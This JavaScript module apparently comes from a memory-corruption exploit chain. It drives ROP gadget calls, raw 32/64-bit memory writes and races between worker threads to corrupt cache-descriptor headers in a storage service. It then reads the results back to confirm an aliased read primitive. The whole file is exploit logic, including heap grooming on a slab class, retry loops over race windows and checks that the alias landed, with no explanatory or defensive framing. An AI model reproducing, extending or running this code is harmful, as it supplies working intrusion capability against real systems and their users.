import coreRuntime, {waitMs} from "../runtime.mjs";
import {readHexBytes} from "./util.mjs";
import {openReservationGroupCycle} from "./group-trace.mjs";
import {isVerboseLogging, log, verboseLog} from "../logger.mjs";
import {
    analyzeWave,
    configurePayload,
    nulWrites
} from "./wave.mjs";

const {
    GADGET_MEMSET,
    allocPage,
    call_rop,
    closeReservationGroup,
    executeWave,
    frameArgSlot,
    hex32,
    ipcStorageRead,
    prepareReleaseRequest,
    resetWaveState,
    roleSendCode,
    write32,
    write64,
    writeDirtyData
} = coreRuntime;

// ----- Cache header installation and retirement -----

/**
 * The signed header writes the dirty byte at +0x11 (T59), and a header shorter than that
 * leaves it alone. The cleanup reads this flag to choose between dropping the entry and
 * retiring it through the retained endpoint.
 */
export function headerLeavesEntryDirty(paddedBytes, previousDirty) {
    if (!Array.isArray(paddedBytes) || paddedBytes.length <= 0x11) {
        return previousDirty === true;
    }

    return paddedBytes[0x11] !== 0;
}

/**
 * Install one cache header copy for the candidate address and return the copy
 * state. A header install runs real waves, so the caller keeps ownership of the
 * retirement flag and of the wave counters.
 */
export async function installAddressHeader(input) {
    const config = input.config;
    const desiredBytes = input.desiredBytes;
    let stageName = input.stageName;
    const REQ = input.REQ;
    let candidateCacheNeedsRetirement = input.candidateCacheNeedsRetirement;
    let copyWavesTotal = input.copyWavesTotal;
    const dirtyFilePath = input.dirtyFilePath;
    const dirtyWriteBuf = input.dirtyWriteBuf;
    const dirtyWritePkt = input.dirtyWritePkt;
    const gates = input.gates;
    const pinPkt = input.pinPkt;
    const pktBuf = input.pktBuf;
    const rawScheduling = input.rawScheduling;
    const rootSession = input.rootSession;
    const savedHandle = input.savedHandle;
    const sendIndices = input.sendIndices;
    const triggerHandle = input.triggerHandle;
    const waveData = input.waveData;
    const waveExtra = input.waveExtra;
    let wavesJoined = input.wavesJoined;
    let wavesStarted = input.wavesStarted;
    const workerResources = input.workerResources;
    let workerStateSafe = input.workerStateSafe;
    const shouldStop = input.shouldStop;
    const fragmentBufs = input.fragmentBufs;
    const triggerBuf = input.triggerBuf;
    let analysis = input.analysis;
    const addressCopyInputs = {...input};
    delete addressCopyInputs.desiredBytes;
    delete addressCopyInputs.stageName;
    delete addressCopyInputs.shouldStop;
    let stoppedByUser = Boolean(shouldStop?.());
    const copyResult = (ok) => ({ok, stoppedByUser, addressCopy: {
        ...addressCopyInputs,
        candidateCacheNeedsRetirement,
        copyWavesTotal,
        wavesJoined,
        wavesStarted,
        workerStateSafe,
        analysis
    }});
    stageName = stageName || "cache-address";
    var padded = desiredBytes.slice();

    if (padded.length === 0 || padded[padded.length - 1] !== 0) {
        padded.push(0);
    }

    addressCopyInputs.addressHeaderDirty =
        headerLeavesEntryDirty(padded, input.addressHeaderDirty);

    var steps;
    try {
        steps = nulWrites(padded);
    } catch {
        return copyResult(false);
    }

    if (!steps.length) {
        return copyResult(false);
    }

    if (stoppedByUser) {
        return copyResult(false);
    }

    const traceRetainedArray = message => {
        if (isVerboseLogging() && stageName === "cache-retained-array") {
            verboseLog(message).catch(() => {});
        }
    };

    traceRetainedArray("PROMOTION TRACE: retained-array copy plan · steps=" + steps.length +
        " bytes=" + padded.length + " dirty=" + addressCopyInputs.addressHeaderDirty);

    for (var stepIdx = 0; stepIdx < steps.length &&
        !stoppedByUser && !shouldStop?.(); stepIdx++) {
        var step = steps[stepIdx];
        var confirmed = false;
        var addrAttempts = 0;
        var acceptedResult = null;
        var addrWinFail = 0, addrPreLow = 0, addrPathMiss = 0;
        var stepCommits = [];
        var stepCommitUnconfirmed = false;
        for (var attempt = 0;
            attempt < config.MAX_ADDRESS_WAVES_PER_STEP &&
            !stoppedByUser && !shouldStop?.(); attempt++) {
            addrAttempts++;

            traceRetainedArray("PROMOTION TRACE: retained-array step " +
                (stepIdx + 1) + "/" + steps.length + " attempt " + addrAttempts +
                " dirty-write start");

            if (!writeDirtyData(savedHandle, dirtyFilePath, config.DIRTY_FILE_SIZE,
                                dirtyWriteBuf, dirtyWritePkt)) {
                return copyResult(false);
            }

            resetWaveState(waveData.frames, waveData.backups, REQ,
                           waveData.pktBackups, gates, waveExtra);
            var payloadSetup = configurePayload(step.bytes,
                                                {config, REQ, fragmentBufs, triggerBuf});

            if (!payloadSetup.configured) {
                return copyResult(false);
            }

            var group = openReservationGroupCycle({config, label: "address-group-cycle", pktBuf, rootSession});

            if (!group.ok) {
                return copyResult(false);
            }

            traceRetainedArray("PROMOTION TRACE: retained-array step " +
                (stepIdx + 1) + "/" + steps.length + " attempt " + addrAttempts +
                " group ready · launch start");

            prepareReleaseRequest(REQ[9], waveData.frames, sendIndices, group);
            write64(frameArgSlot(waveData.frames[12].frame,
                                 waveData.frames[12].count, sendIndices[12], 0),
                    BigInt(triggerHandle));
            write32(pinPkt + 0x18n, 1009n);

            var wave = executeWave(waveData.frames, rawScheduling,
                                   workerResources, gates, sendIndices,
                                   config.workerRoles);

            traceRetainedArray("PROMOTION TRACE: retained-array step " +
                (stepIdx + 1) + "/" + steps.length + " attempt " + addrAttempts +
                " launch done · created=" + wave.created + " pinned=" + wave.pinned +
                " started=" + wave.started + " joined=" + wave.joined);

            wavesStarted += wave.started === config.WORKER_COUNT
                ? 1 : 0;

            if (wave.created < config.WORKER_COUNT ||
                wave.pinned < config.WORKER_COUNT ||
                wave.started < config.WORKER_COUNT) {

                var releaseCode = roleSendCode(waveData.frames, 9,
                                               sendIndices[9]);
                closeReservationGroup(group,
                                      wave.created < config.WORKER_COUNT ||
                        releaseCode !== 0, pktBuf);
                workerStateSafe = wave.workerStateSafe === true;
                return copyResult(false);
            }

            if (wave.joined < config.WORKER_COUNT) {
                workerStateSafe = false;
                return copyResult(false);
            }

            wavesJoined++;

            var result = analyzeWave(wave, waveData, group, false, analysis);
            var commitNumber = Number(result.commitResult) >>> 0;
            stepCommits.push(commitNumber);

            if (commitNumber !== 0) {
                stepCommitUnconfirmed = true;
            }

            analysis = {...analysis, pinHandle: result.pinHandle,
                pinFirstWaveQualified: result.pinFirstWaveQualified};
            var releaseWasSent = roleSendCode(waveData.frames, 9,
                                              sendIndices[9]) === 0;
            closeReservationGroup(group, !releaseWasSent, pktBuf);
            copyWavesTotal++;

            traceRetainedArray("PROMOTION TRACE: retained-array step " +
                (stepIdx + 1) + "/" + steps.length + " attempt " + addrAttempts +
                " group closed");

            var accepted = result.window && result.preReleaseUsed !== null &&
                result.preReleaseUsed >= config.FIELD_MINIMUM_CACHE_HELD &&
                result.blockingPaths.length === 0;

            if (!accepted) {
                if (!result.window) {
                    addrWinFail++;
                } else if (result.preReleaseUsed === null ||
                         result.preReleaseUsed < config.FIELD_MINIMUM_CACHE_HELD) {
                    addrPreLow++;
                } else {
                    addrPathMiss++;
                }
            }

            if (accepted) {
                acceptedResult = result;
                candidateCacheNeedsRetirement = true;
                confirmed = true;
            }

            // Let controller actions run between two copy waves.
            await waitMs(0);

            if (shouldStop?.()) {
                stoppedByUser = true;
            }

            if (confirmed || stoppedByUser) {
                break;
            }
        }

        if (stoppedByUser) {
            if (isVerboseLogging()) {
                await verboseLog(stageName + " stopped during step " +
                    (stepIdx + 1) + "/" + steps.length + " after " +
                    addrAttempts + " waves.");
            }

            return copyResult(false);
        }

        if (confirmed) {
            if (isVerboseLogging()) {
                await verboseLog(stageName + " step " +
                    (stepIdx + 1) + "/" + steps.length + " accepted after " +
                    addrAttempts + " waves" +
                    (acceptedResult?.margin != null
                        ? " · margin=" + acceptedResult.margin + "/300µs" : "") +
                    (acceptedResult?.preReleaseUsed != null
                        ? " · cache=0x" +
                          Number(acceptedResult.preReleaseUsed).toString(16) : "") +
                    " · commits=" + stepCommits.map(hex32).join(",") + ".");
            }

            /*
             * Give the host time to receive the accepted wave and step summary before
             * the next cache-address step or the verification reads begin.
             */
        } else {
            if (isVerboseLogging()) {
                await verboseLog(stageName + " step " +
                    (stepIdx + 1) + "/" + steps.length + " rejected after " +
                    addrAttempts + " waves: window=" + addrWinFail + ", cache=" + addrPreLow + ", path=" + addrPathMiss +
                    " · commits=" + stepCommits.map(hex32).join(",") + ".");
            }
        }

        /*
         * The copy path treats a non-zero Commit as fatal because the 3 MiB dirty write
         * stays outstanding. This path does not act on it yet, so name it when it happens:
         * one run says whether the guard is worth adding, and no silent non-zero is lost.
         */
        if (stepCommitUnconfirmed) {
            await log(stageName + " step " + (stepIdx + 1) + "/" + steps.length +
                " saw a non-zero Commit result (" + stepCommits.map(hex32).join(",") +
                "); the 3 MiB dirty write stays outstanding.");
        }

        if (!confirmed) {
            return copyResult(false);
        }
    }

    if (shouldStop?.()) {
        stoppedByUser = true;
    }

    return copyResult(!stoppedByUser);
}
/**
 * Prove that the cache entry offset lands on the bucket period the address plan
 * assumes: install the prefix, zero byte 0, then read the alias back.
 */
export async function qualifyCacheBucketPeriod(input) {
    const candidateHandle = input.candidateHandle;
    const primeHex = input.primeHex;
    const storageHandle = input.storageHandle;
    let addressCopy = input.addressCopy;
    const shouldStop = input.shouldStop;
    var controlBuf = allocPage(0x1000);
    call_rop(GADGET_MEMSET, controlBuf, 0xA5n, 16n);
    var control = ipcStorageRead(storageHandle, 0x28000, 16, controlBuf);

    if (control.error !== 0) {
        return {ok: false, addressCopy};
    }

    /*
     * Mirror the reference two-copy test: install the UTF-8 prefix first, then put a
     * NUL in byte 0 so the signed entry offset becomes 0x28000.
     */
    var prefixCopy = await installAddressHeader({...addressCopy,
        desiredBytes: [0xC2, 0x80, 0x02],
        stageName: "cache-period-prefix", shouldStop});
    addressCopy = prefixCopy.addressCopy;
    var periodPrefixOk = prefixCopy.ok;
    var periodZeroOk = false;

    if (periodPrefixOk) {
        var zeroCopy = await installAddressHeader({...addressCopy,
            desiredBytes: [], stageName: "cache-period-zero", shouldStop});
        addressCopy = zeroCopy.addressCopy;
        periodZeroOk = zeroCopy.ok;
    }

    var periodAliasOk = false;

    if (periodZeroOk) {
        var periodBuf = allocPage(0x1000);
        call_rop(GADGET_MEMSET, periodBuf, 0xA5n, 16n);
        var periodRead = ipcStorageRead(candidateHandle, 0x28000, 16, periodBuf);
        var periodHex = periodRead.error === 0
            ? readHexBytes(periodBuf, 16) : "";
        periodAliasOk = periodRead.error === 0 && periodHex === primeHex;
    }

    /*
     * Leave the candidate in this measured state; the next address-header copy replaces all 0x28
     * bytes. A refusal here means the entry offset did not behave as the reference two-copy test
     * expects: original file bytes mean the read never reached the descriptor the header was
     * written into, a partial match means it landed on a neighbouring field, and an unreadable
     * offset points at the read itself.
     */
    if (!periodAliasOk) {
        await log("CACHE PERIOD: refused · read@0x28000=" + (periodHex || "unreadable") +
            " · prime=" + String(primeHex || "").slice(0, 32) +
            " · prefix=" + (periodPrefixOk ? "ok" : "failed") +
            " · zero=" + (periodZeroOk ? "ok" : "failed"));
    } else {
        if (isVerboseLogging()) {
            await verboseLog("CACHE PERIOD: qualified · read@0x28000=" + periodHex);
        }
    }

    return {ok: periodAliasOk, addressCopy};
}

/**
 * Read the alias offset through the original storage handle instead of the candidate one. Both
 * handles belong to the same save, so they hold separate cache entries, and the copy waves reach
 * whichever entry sits closest to the freed reservation block. Read-only.
 */
export function inspectStorageAliasCrossRead(input) {
    var config = input?.config;
    var storageHandle = input?.storageHandle;
    var baselineHex = input?.aliasControlHex;
    var offsetZeroHex = input?.primeHex;

    if (!config || !storageHandle || !baselineHex || !offsetZeroHex) {
        return {state: "unavailable", error: null, readbackHex: null,
            detail: "cross-read baseline missing"};
    }

    try {
        var crossBuf = allocPage(0x1000);
        call_rop(GADGET_MEMSET, crossBuf, 0xA5n, 16n);
        var crossRead = ipcStorageRead(storageHandle, config.ALIAS_OFFSET, 16, crossBuf);

        if (!crossRead || crossRead.error !== 0) {
            return {state: "unavailable", error: crossRead?.error ?? null,
                readbackHex: null, detail: "storage alias read failed"};
        }

        var crossHex = readHexBytes(crossBuf, 16);

        if (crossHex === offsetZeroHex) {
            return {state: "aliased", error: crossRead.error, readbackHex: crossHex};
        }

        if (crossHex === baselineHex) {
            return {state: "unchanged", error: crossRead.error, readbackHex: crossHex};
        }

        return {state: "changed", error: crossRead.error, readbackHex: crossHex};
    } catch (error) {
        return {state: "unavailable", error: null, readbackHex: null,
            detail: String(error?.message || error)};
    }
}

/**
 * Which primed handle owns the alias when the candidate's own readback stayed original.
 *
 * The aim lands at chunk 0 of the class-51 slab carved above the anchor, so the handle that
 * opened that slab answers `aliased` at the alias offset: the pin when the class-51 stock ran
 * out at the third open, the absorber when it ran out at the fourth, and the primary storage
 * when the stock was exhausted by the first two opens. `absorberStates` takes one state or one
 * state per absorber witness, so a rescue attempt with extra absorbers names the same target.
 * `changed` is not a usable alias: its read came back as neither the prime nor the baseline
 * bytes.
 *
 * @param {string|null} pinState The pin handle's cross-read state.
 * @param {string|string[]|null|undefined} absorberStates The absorber witness state(s).
 * @param {string|null} [storageState] The primary storage's cross-read state.
 * @returns {string|null} `"pin"`, `"absorber"`, `"storage"` or null when no swap is warranted.
 */
export function pickAliasSwapTarget(pinState, absorberStates, storageState) {
    if (pinState === "aliased") {
        return "pin";
    }

    const states = Array.isArray(absorberStates) ? absorberStates : [absorberStates];

    if (states.includes("aliased")) {
        return "absorber";
    }

    if (storageState === "aliased") {
        return "storage";
    }

    return null;
}

/**
 * Read the first block through a storage so its descriptor for bucket 0 owns a real block.
 * The alias header rewrites only a descriptor's key and range: a handle that was never read
 * has no block behind that entry, so priming it is what turns a header landing in its array
 * into a usable alias and makes a later read at ALIAS_OFFSET safe. Read-only.
 */
export function primeStorageOffsetZero(input) {
    const storageHandle = input?.storageHandle;

    if (!storageHandle) {
        return {ok: false, error: null, hex: null, detail: "storage handle missing"};
    }

    try {
        const buffer = allocPage(0x1000);
        call_rop(GADGET_MEMSET, buffer, 0xA5n, 16n);
        const read = ipcStorageRead(storageHandle, 0, 16, buffer);

        if (!read || read.error !== 0) {
            return {ok: false, error: read?.error ?? null, hex: null, detail: "prime read failed"};
        }

        return {ok: true, error: read.error, hex: readHexBytes(buffer, 16)};
    } catch (error) {
        return {ok: false, error: null, hex: null, detail: String(error?.message || error)};
    }
}

// ----- Alias readback across the cache buckets -----

/*
 * The content cache holds 10 descriptors and serves a read from the descriptor at
 * (offset >> 14) % 10 (T59). ALIAS_OFFSET is a multiple of the 0x28000 period, so
 * ALIAS_OFFSET + slot * CONTROL_SIZE makes the readback slot and the bucket index the
 * same number.
 */
const READBACK_SLOT_LIMIT = 10;

/**
 * How many descriptors a readback covers, capped at the array size. `requested` lets the
 * cleanup check keep its single-descriptor read on a freshly opened handle.
 */
function readbackSlotCount(config, requested) {
    const value = requested ?? config?.ALIAS_READBACK_SLOTS ?? 1;

    if (!Number.isSafeInteger(value) || value < 1) {
        return 1;
    }

    return Math.min(value, READBACK_SLOT_LIMIT);
}

function readbackSlotOffset(config, slot) {
    return config.ALIAS_OFFSET + slot * config.CONTROL_SIZE;
}

function readSlotHex(candidateHandle, config, slot, buffer) {
    call_rop(GADGET_MEMSET, buffer, 0xA5n, 16n);
    const read = ipcStorageRead(candidateHandle, readbackSlotOffset(config, slot), 16, buffer);

    if (!read || read.error !== 0) {
        return {ok: false, error: read?.error ?? null};
    }

    return {ok: true, hex: readHexBytes(buffer, 16)};
}

/**
 * Give slots 1 to 9 a cached block before the copy, and return the bytes each slot must
 * still show afterwards.
 *
 * The copy's 18-byte prefix rewrites a descriptor's key and leaves the rest of the
 * descriptor alone. An empty descriptor has no block behind it, so a readback of that slot
 * after a displaced copy is not a safe read. One 16-byte read per slot primes a real block,
 * which makes the later readback safe and turns "this slot changed" into a measurement.
 *
 * Slot 0 is not primed: it must keep the offset-0 block that the alias turns into the
 * prime, and its expected bytes are the alias control read the caller already took.
 */
export function captureReadbackBaselines(candidateHandle, config, aliasControlHex) {
    const slots = readbackSlotCount(config);
    const baselines = new Array(slots).fill(null);

    baselines[0] = aliasControlHex || null;

    if (!candidateHandle || slots < 2) {
        return baselines;
    }

    try {
        const buffer = allocPage(0x1000);

        for (let slot = 1; slot < slots; slot++) {
            const read = readSlotHex(candidateHandle, config, slot, buffer);

            if (read.ok) {
                baselines[slot] = read.hex;
            }
        }
    } catch {
        /* A failed prime leaves its slot uncompared; slot 0 still answers the attempt. */
    }

    return baselines;
}

/**
 * Name what one readback slot shows. Slot 0 keeps the original vocabulary; the other
 * slots compare against their primed baseline, so "moved" means the copy changed the
 * descriptor's key.
 */
function classifyReadbackSlot(slot, hex, addressCopy) {
    if (hex === addressCopy.primeHex) {
        return slot === 0 ? "aliased" : "prime";
    }

    if (slot === 0) {
        return hex === addressCopy.aliasControlHex ? "original" : "unexpected";
    }

    const baselines = addressCopy.readbackBaselines;

    if (Array.isArray(baselines) && typeof baselines[slot] === "string") {
        return hex === baselines[slot] ? "intact" : "moved";
    }

    return "uncompared";
}

/**
 * Turn the per-slot results into one verdict. A move outside slot 0 means the copy landed
 * on another descriptor: the alias exists, but the pipeline reads slot 0, so the attempt
 * cannot use it. The landing slot is the measurement, not just a failure.
 */
function buildReadbackVerdict(results, firstMoved, primeSlot) {
    const slot0 = results.find(entry => entry.slot === 0);

    if (firstMoved !== null || primeSlot !== null) {
        const slot = firstMoved ?? primeSlot;
        const landing = results.find(entry => entry.slot === slot);

        return {state: "displaced", slot, primeSlot,
            error: 0, readbackHex: landing?.hex ?? null, slots: results};
    }

    if (slot0?.state === "original") {
        return {state: "original", slot: null, primeSlot: null,
            error: 0, readbackHex: slot0.hex, slots: results};
    }

    return {state: slot0?.state ?? "unavailable", slot: null, primeSlot: null,
        error: 0, readbackHex: slot0?.hex ?? null, slots: results};
}

/**
 * Name what the readback means for the next action. `original` covers two situations that
 * need opposite responses: no primed descriptor moved at all, so the copy never reached the
 * array and retrying the same offset can work; or one descriptor moved, so the copy landed
 * inside the band and the offset is off by a multiple of 0x90. A caller that reads only the
 * verdict cannot tell them apart, which is why the classification travels with the result.
 */
function aliasMissOf(result) {
    if (result.state === "aliased") {
        return "hit";
    }

    if (result.state === "displaced") {
        return "band";
    }

    if (result.state === "original") {
        const moved = (result.slots || [])
            .some(entry => entry.slot > 0 && (entry.state === "moved" || entry.state === "prime"));

        return moved ? "band" : "total";
    }

    return "state";
}

function withAliasMiss(result) {
    return {...result, miss: aliasMissOf(result)};
}

/**
 * Read the alias back through the cache descriptors. Slot 0 answers the production
 * question ("is the alias installed?"), slots 1 to 9 answer the placement question
 * ("did the copy land on another descriptor?") that only a primed baseline makes
 * visible.
 *
 * Read-only, so it is safe to call when a verdict is needed.
 */
export function inspectCandidateCacheAlias(candidateHandle, addressCopy) {
    const config = addressCopy?.config;
    const baseline = addressCopy?.aliasControlHex;
    const aliasBytes = addressCopy?.primeHex;

    if (!config || !baseline || !aliasBytes || baseline === aliasBytes) {
        return withAliasMiss({state: "unavailable", slot: null, detail: "distinct baseline missing",
            slots: []});
    }

    const slots = readbackSlotCount(config, addressCopy?.readbackSlots);

    try {
        const verifyBuf = allocPage(0x1000);
        const results = [];
        let firstMoved = null;
        let primeSlot = null;
        let aliasHex = null;

        for (let slot = 0; slot < slots; slot++) {
            const read = readSlotHex(candidateHandle, config, slot, verifyBuf);

            if (!read.ok) {
                if (slot === 0) {
                    return withAliasMiss({state: "unavailable", slot: 0, error: read.error,
                        detail: "candidate alias read failed", slots: results});
                }

                results.push({slot, state: "error", hex: null});
                continue;
            }

            const state = classifyReadbackSlot(slot, read.hex, addressCopy);
            results.push({slot, state, hex: read.hex});

            if (slot === 0 && state === "aliased") {
                aliasHex = read.hex;
            }

            if (state === "moved" && firstMoved === null) {
                firstMoved = slot;
            }

            if (state === "prime" && primeSlot === null) {
                primeSlot = slot;
            }
        }

        /*
         * Slot 0 answers the production question, but the other slots still have to be
         * read: the promotion accepts a filled array by checking what they hold, so a
         * primed descriptor that moved is a promotion failure disguised as a success.
         */
        if (aliasHex !== null) {
            return withAliasMiss({state: "aliased", slot: 0, primeSlot, error: 0,
                readbackHex: aliasHex, slots: results});
        }

        return withAliasMiss(buildReadbackVerdict(results, firstMoved, primeSlot));
    } catch (error) {
        return withAliasMiss({state: "unavailable", slot: null,
            detail: String(error?.message || error), slots: []});
    }
}
